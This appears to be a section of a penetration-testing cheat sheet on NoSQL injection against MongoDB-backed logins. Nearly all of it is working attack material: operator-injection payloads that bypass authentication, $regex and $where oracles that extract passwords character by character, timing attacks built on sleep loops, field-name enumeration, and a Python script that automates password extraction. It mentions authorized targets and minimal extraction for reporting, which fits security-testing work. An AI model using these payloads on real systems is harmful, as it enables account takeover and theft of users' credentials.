# Auth Bypass & Blind Data Extraction

The two payoffs that score: logging in without credentials, and pulling data out when
nothing reflects. MongoDB unless noted. Legend: `‹…›` placeholder · `▸` technique ·
`⚑` gotcha · `★` high-signal.

---

## 1. Authentication bypass

A login does `db.users.findOne({username:‹u›, password:‹p›})` and issues a session on any
match. Operator injection makes the match succeed without knowing the password.

**▸ Match any user ★** — `$ne null` / `$gt ""` on both fields.
```json
{"username":{"$ne":null},"password":{"$ne":null}}
{"username":{"$gt":""},"password":{"$gt":""}}
```
```
username[$ne]=invalid&password[$ne]=invalid
```
⚑ You become **whichever document the driver returns first** — rarely admin. Steer it:

**▸ Pin the account, bypass the password ★** — know/guess the username, only operator-ize
the password.
```json
{"username":"admin","password":{"$ne":"wrong"}}
{"username":"admin","password":{"$gt":""}}
{"username":"admin","password":{"$regex":".*"}}
```

**▸ Steer with `$in`/`$regex`** when you don't know the exact admin username.
```json
{"username":{"$in":["admin","administrator","root","superadmin"]},"password":{"$gt":""}}
{"username":{"$regex":"^admin"},"password":{"$gt":""}}
```

**▸ `$or`-inject** when the whole body is splatted into the query.
```json
{"username":"x","password":"y","$or":[{},{"a":"a"}]}
```

**▸ Syntax-injection login bypass** (string context / `$where` / engine-native).
```
admin' || '1'=='1        admin'%00        admin'--      (CQL/Cypher)
```

⚑ **Registration-first trick:** if you can register, create a user whose name is a regex
metacharacter or a known-admin substring, or use the bypass to enumerate which usernames
exist (a successful `{"$ne":null}` + `username:"admin"` tells you `admin` exists).

---

## 2. Password / secret brute via `$regex`

`$regex` is the char-by-char oracle. Pin the account, then grow an anchored prefix; a
successful login/response = the prefix is correct.

```json
{"username":"admin","password":{"$regex":"^a"}}      // TRUE ⇒ starts with 'a'
{"username":"admin","password":{"$regex":"^ad"}}
{"username":"admin","password":{"$regex":"^adm"}}    // ... until full value recovered
{"username":"admin","password":{"$regex":"^admin$"}} // $ confirms exact end
```
Urlencoded form:
```
username[$ne]=x&password[$regex]=^a
username[$ne]=x&password[$regex]=md.*
```
⚑ Exclude regex metachars from your brute charset (`* + . ? | ^ $ ( ) [ ] { } \`); escape a
literal `.` as `\.`. Hashed passwords only yield the **hash** chars (hex/base64) — still
useful for offline cracking and for low-entropy tokens/OTPs/reset codes stored in plaintext.

---

## 3. Field length discovery

Pin length before char-walking to bound the work.
```
password[$regex]=^.{8}$           // TRUE ⇒ exactly 8 chars
password[$regex]=.{3}             // contains at least 3 chars
```
```
' && this.password.length==8 || 'a'=='b        // $where length oracle
```

---

## 4. Blind extraction with `$where` (when `$regex` is filtered)

JavaScript boolean oracle, one char at a time. Pair a TRUE and FALSE response first (`03`
§A5).
```
admin' && this.password[0]=='a' || 'a'=='b
admin' && this.password.charCodeAt(0)>77 || 'a'=='b      // binary search: ~7 req/char
admin' && this.password.match(/^abc/) || 'a'=='b         // prefix via JS regex
```
Top-level `$where` form (body splatted):
```json
{"username":"admin","$where":"this.password[0]=='a'"}
```

---

## 5. Timing-based extraction (no visible differential)

Make the engine sleep when the guess holds; measure response time vs a FALSE baseline.
```json
{"$where":"sleep(5000)"}                                 // confirm the primitive
```
```
admin'+function(x){if(x.password[0]==='a'){sleep(5000)};}(this)+'
admin'+function(x){var t=new Date(new Date().getTime()+5000);while((x.password[0]==='a')&&t>new Date()){};}(this)+'
```
⚑ Use a 5–10s delay, repeat, compare to baseline (network jitter). ⚑ No sleep primitive on
Cassandra CQL — use boolean/`ALLOW FILTERING` instead.

---

## 6. Field-name & collection enumeration

You often don't know field names (`password`? `passwd`? `pwd_hash`?). Enumerate them.

**▸ `Object.keys(this)` char-by-char ★** — leak each field name.
```json
{"$where":"Object.keys(this)[0].match('^.{0}a.*')"}      // 1st field, 1st char = 'a'
{"$where":"Object.keys(this)[1].match('^.{0}p.*')"}      // 2nd field starts with 'p'
```

**▸ Field count.**
```
' && Object.keys(this).length==5 || 'a'=='b
```

**▸ Field existence (known candidates).**
```
admin' && this.isAdmin!=undefined || 'a'=='b
user[$exists]=true
```

**▸ `$type` fingerprint** — decide whether a field is string/array/object before building
operators.
```json
{"token":{"$type":"string"}}        {"roles":{"$type":"array"}}
```

⚑ MongoDB queries are scoped to one **collection** chosen server-side; you usually can't
hop collections from a `find`. To reach other collections you need an **aggregation
`$lookup`** (`04`), a second-order/stored path, or a separate endpoint querying that
collection.

---

## 7. Automating the grind

Once a manual oracle (boolean/regex/timing) is confirmed, script it or hand it to a tool
(`09`): NoSQLMap and nosqli (digininja) automate `$regex`/`$where` extraction; a Burp
Intruder (cluster-bomb over position×char) or a small Python loop works for custom oracles.

```python
# sketch: $regex prefix-walk oracle (authorized targets only)
import requests, string
host, known = "https://‹host›/login", ""
charset = string.ascii_letters + string.digits
while True:
    for c in charset:
        r = requests.post(host, json={"username":"admin",
              "password":{"$regex":"^"+known+c}})
        if "dashboard" in r.text or r.status_code == 302:   # the TRUE signal
            known += c; print(known); break
    else:
        break
```

> Extract only the minimum that proves severity (one admin credential, a length + first
> few chars). Don't mass-dump real users' secrets to "prove" it — note the full-DB
> capability in the report instead (`07`).
